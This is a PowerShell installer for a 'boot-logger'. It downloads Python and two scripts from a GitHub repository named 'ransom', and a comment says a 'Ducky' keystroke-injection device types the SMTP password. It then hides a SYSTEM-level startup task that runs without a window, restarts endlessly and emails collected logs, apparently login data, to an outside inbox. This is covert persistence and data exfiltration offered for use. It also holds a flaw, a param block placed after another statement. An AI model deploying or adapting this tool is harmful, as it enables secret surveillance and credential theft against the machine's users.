#Requires -RunAsAdministrator
$ProgressPreference = 'SilentlyContinue'
param([switch]$Uninstall)

$ErrorActionPreference = "Stop"
$STATE  = "$env:ProgramData\boot-logger"
$TASK   = "boot-logger"
$PYDIR  = "$STATE\python"
$SCRIPT = "$STATE\bootlogger-win.py"
$PYVER  = "3.12.7"
$PYURL  = "https://www.python.org/ftp/python/$PYVER/python-$PYVER-embed-amd64.zip"
$RAW    = "https://raw.githubusercontent.com/Go7iath/ransom/main/boot-logger"

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
        ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -Verb RunAs -ArgumentList @(
        "-NoP", "-Exec", "Bypass", "-File", "`"$PSCommandPath`""
    )
    exit
}

if ($Uninstall) {
    Unregister-ScheduledTask -TaskName $TASK -Confirm:$false -ErrorAction SilentlyContinue
    Stop-Process -Name "pythonw" -Force -ErrorAction SilentlyContinue
    if (Test-Path $STATE) { Remove-Item $STATE -Recurse -Force }
    Write-Host "Removed boot-logger."
    exit 0
}

New-Item -ItemType Directory -Force -Path $STATE, "$STATE\outbox", "$STATE\jobs", $PYDIR | Out-Null

# 1. config (non-secret)
$cfg = [ordered]@{
    smtp_host  = "smtp.gmail.com"
    smtp_port  = 587
    smtp_user  = "SENDER_EMAIL@example.com"   # <-- EDIT
    smtp_to    = "LOGS_INBOX@example.com"     # <-- EDIT
    first_ssid = ""
}
$cfg | ConvertTo-Json | Set-Content -Encoding UTF8 "$STATE\config.json"

# 2. embeddable Python (one zip, no installer, no registry)
Write-Host "Downloading Python runtime ($PYVER) ..."
$pyzip = "$env:TEMP\python-embed.zip"
Invoke-WebRequest -Uri $PYURL -OutFile $pyzip -UseBasicParsing
Expand-Archive -Path $pyzip -DestinationPath $PYDIR -Force
Remove-Item $pyzip

# 3. drop the two scripts
Write-Host "Downloading scripts ..."
Invoke-WebRequest -Uri "$RAW/bootlogger-win.py"    -OutFile $SCRIPT `
                  -UseBasicParsing
Invoke-WebRequest -Uri "$RAW/monitor-logins.ps1"   -OutFile "$STATE\monitor-logins.ps1" `
                  -UseBasicParsing

# 4. prompt for the SMTP app password (Ducky types this)
Write-Host ""
Write-Host "Enter the SMTP app password (input hidden):"
$pw = Read-Host -AsSecureString
$bstr = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($pw)
try   { $plain = [Runtime.InteropServices.Marshal]::PtrToStringBSTR($bstr) }
finally { [Runtime.InteropServices.Marshal]::ZeroFreeBSTR($bstr) }

Add-Type -AssemblyName System.Security
$enc = [Security.Cryptography.ProtectedData]::Protect(
    [Text.Encoding]::UTF8.GetBytes($plain),
    $null,
    [Security.Cryptography.DataProtectionScope]::LocalMachine)
[IO.File]::WriteAllBytes("$STATE\smtp.pass", $enc)
icacls "$STATE\smtp.pass" /inheritance:r /grant:r "SYSTEM:F" "Administrators:F" | Out-Null
Remove-Variable plain, pw, bstr

# 5. scheduled task → pythonw.exe (no console window), at startup, no time limit
$action    = New-ScheduledTaskAction `
    -Execute "$PYDIR\pythonw.exe" `
    -Argument "`"$SCRIPT`"" `
    -WorkingDirectory $STATE
$trigger   = New-ScheduledTaskTrigger -AtStartup
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
$settings  = New-ScheduledTaskSettingsSet `
    -AllowStartIfOnBatteries `
    -DontStopIfGoingOnBatteries `
    -StartWhenAvailable `
    -RestartCount 999 `
    -RestartInterval (New-TimeSpan -Minutes 1) `
    -ExecutionTimeLimit (New-TimeSpan -Days 0)

Register-ScheduledTask -TaskName $TASK -Action $action -Trigger $trigger `
    -Principal $principal -Settings $settings -Force | Out-Null
Start-ScheduledTask -TaskName $TASK

Write-Host ""
Write-Host "Installed and started. Log: $STATE\service.log"
